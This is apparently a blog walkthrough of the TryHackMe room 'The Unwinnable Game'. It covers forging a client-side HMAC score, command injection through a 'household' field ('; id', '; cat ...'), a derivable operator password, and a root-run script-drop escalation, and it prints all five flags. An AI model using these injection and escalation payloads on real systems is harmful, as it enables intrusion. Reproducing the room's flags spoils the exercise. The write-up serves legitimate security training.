---
title: "TryHackMe The Unwinnable Game: Forged Score to Relay Root"
date: 2026-12-21T09:14:00+05:30
lastmod: 2026-12-21T09:14:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq1/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Boot2Root
  - command injection
  - client-side security
  - HMAC
  - privilege escalation
  - Side Quest

draft: false
description: "TryHackMe The Unwinnable Game walkthrough: forge the client-side HMAC score to reach the vault, command-inject the recovery relay, and chain to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|SQ1: The Unwinnable Game |![SQ1 The Unwinnable Game room icon](https://cdn-images.tryhackme.com/room-icons/6093e17fa004d20049b6933e-1796019603930)|

SQ1: The Unwinnable Game opens the 2026 Side Quest series, and it is a tidy Boot2Root that rewards reading code over playing fair. The town of Cypher Creek is locked out of its files by the Bandit Yeti's ransom portal: beat the game and the files come back. Nobody has ever won, because the game is unwinnable by design. The objective is to refuse to play it straight, break the box behind the portal, and find out who really runs the relay.

It is an Easy box, but the chain touches five distinct ideas: a client-side scoreboard, command injection, a deterministic credential, and a root file-drop runner. In the same spirit as [Creative](/post/thm-room-creative/) (another recent Boot2Root) and [Anonymous](/post/thm-room-anonymous/) (a scheduled-task root), the lesson is that each layer trusts the one below it a little too much. Every command below ran from the AttackBox over the room VPN.

## Recon

Two ports. SSH, and a Flask dev server on an unusual port.

```bash
  # nmap from the AttackBox against the target
nmap -sC -sV -T4 10.49.190.67
  # 22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu
  # 31337/tcp open  http     Werkzeug/3.1.9 Python/3.12.3   "Yeti's Ransom Portal"
```

Port 31337 serves the portal: a whack-a-Yeti game on a 3x3 grid. Click the Yeti before he vanishes, and each round the window shrinks by 25 percent, so it quickly becomes physically impossible. That is the point.

![The Yeti's Ransom Portal, a whack-a-Yeti grid game that is unwinnable by design](/img/thm-sq1/01-portal.png)

## Flag 1: beat the unwinnable game

The game logic is all client side. `/static/game.js` hands you the whole trick:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  // if data.won -> window.location.href = "/vault"
}
```

The server validates the score with an HMAC, but the signing key sits in the JavaScript the server itself handed you. That is not authentication, it is a formality. Forge any score with a valid signature and the server believes it. The hint "yeti loves round numbers" is a nudge, but in practice any score at all is accepted:

```bash
S="yeti-loves-round-numbers"; sc=1000
sig=$(printf "%s" "$sc" | openssl dgst -sha256 -hmac "$S" | sed 's/.*= //')
curl -s -c cj -X POST http://10.49.190.67:31337/api/score \
  -H 'Content-Type: application/json' -d "{\"score\": $sc, \"sig\": \"$sig\"}"
  # {"message":"That's... not supposed to happen.","ok":true,"won":true}
```

The win sets a session cookie, and `/vault` opens with the first flag printed on the page: **THM{never_trust_a_client_side_scoreboard}**.

## Flag 2: command injection in the recovery relay

The vault has a "File recovery" form that posts a `household` name to `/api/recover`. The server runs a helper script and passes the name straight through, so a shell metacharacter breaks straight out:

```bash
curl -s -b cj -X POST http://10.49.190.67:31337/api/recover \
  --data-urlencode 'household=creekside_inn; id'
  # ...restoring files to creekside_inn... done.
  # uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

Command execution as the `relay` user. The script behind it confirms the sin, right down to the author's own comment:

```bash
  # /opt/cypher-stream/recover.sh
name="$1"
enc="/opt/cypher-stream/queue/${name}.enc"
echo "[recover] searching the Cypher Stream for '${name}'..."
  # "The portal passes the household name straight through. (B.)"
```

The user flag sits in relay's home: **THM{the_stream_gives_up_its_files}**.

{{< ad >}}

## Flag 3: the relay left notes to itself

Relay's `/opt/cypher-stream` directory holds the next two pieces. A notes file carries flag three directly:

```bash
curl -s -b cj -X POST http://10.49.190.67:31337/api/recover \
  --data-urlencode 'household=x; cat /opt/cypher-stream/flag_enum.txt'
  # THM{the_key_was_hiding_in_the_comments}
```

**THM{the_key_was_hiding_in_the_comments}**, which is exactly the lesson of the whole box.

## Flag 4: the same recipe, every time

Next to it is `keygen.py`, the operator account's password rotation tool. It is "deterministic, no state to lose, no secret to leak in a config file," which is precisely the weakness:

```python
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

The password is `sha256(hostname + salt)[:16]`. Both inputs are recoverable from the box, so just run the tool to print the operator password, then `su operator`. The target's SSH only accepts public keys, so there is no password login to use it on; instead I drove `su` through a small Python pty helper from the relay webshell. "If you're spraying passwords, you've wandered off," the room warns, and that holds: this is one derived credential, not a guess. Operator's own flag is the recipe itself: **THM{same_recipe_every_time}**.

## Flag 5: who really runs the relay

Operator has no sudo. What it has is a maintenance directory, and a root-owned runner that watches it:

```python
  # /opt/cypher-stream/relay-maintenance-runner.py  (runs as root)
TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid
  # for each regular file owned by operator in TASKS_DIR:
  #     subprocess.run(["/bin/bash", path], timeout=10)   # then delete it
```

Root executes any script operator drops in that directory, then cleans it up. "The operator account is not trusted with sudo," the comment says, but the runner hands operator root anyway. As operator, drop a one-line script that dumps the root flag somewhere world-readable, wait a few seconds for the next pass, and read it back:

```bash
  # as operator
cat > ~/maintenance/pwn.sh <<'EOS'
#!/bin/bash
id > /tmp/.r 2>&1
cat /root/root.txt >> /tmp/.r
chmod 644 /tmp/.r
EOS
chmod +x ~/maintenance/pwn.sh
  # a few seconds later, read /tmp/.r as any user:
  # uid=0(root) gid=0(root) groups=0(root)
  # THM{the_yeti_trusted_too_soon}
```

Root, and the final flag: **THM{the_yeti_trusted_too_soon}**. The whole chain, reproduced from the forged score through to the root flag:

![Terminal reproduction of the full chain: forged winning score, prize flag, command injection as relay, the deterministic operator password, and the root flag from the maintenance runner](/img/thm-sq1/02-exploit-chain.png)

![TryHackMe The Unwinnable Game completed at 100 percent with all five flags](/img/thm-sq1/03-room-complete.jpg)

## Two takeaways

First, a signature is only as trustworthy as its key, and a key your server ships to the browser is not a secret. The scoreboard HMAC looked like server-side validation but every input to it (the secret, the score, the algorithm) was client-controlled, so the check proved nothing. The same pattern shows up in real applications as signed-but-client-keyed JWTs, "tamper-proof" prices in hidden form fields, and feature flags gated on values the client computes. Validate on the server with a secret the client never sees, or do not call it validation.

Second, every privilege boundary on this box was crossed by trusting its input. The relay trusted the household name and handed out command execution. The operator password trusted that the hostname and salt were secret when both were on disk. The root runner trusted that an operator-owned script was safe to run as root. A deterministic credential is a convenience that doubles as a backdoor the moment an attacker can read its recipe, and a privileged process that executes attacker-writable files is a root shell with extra steps. Boundaries have to distrust what crosses them, which is the thing the Yeti forgot.

Room solved 100%: 1 task, 5 flags.
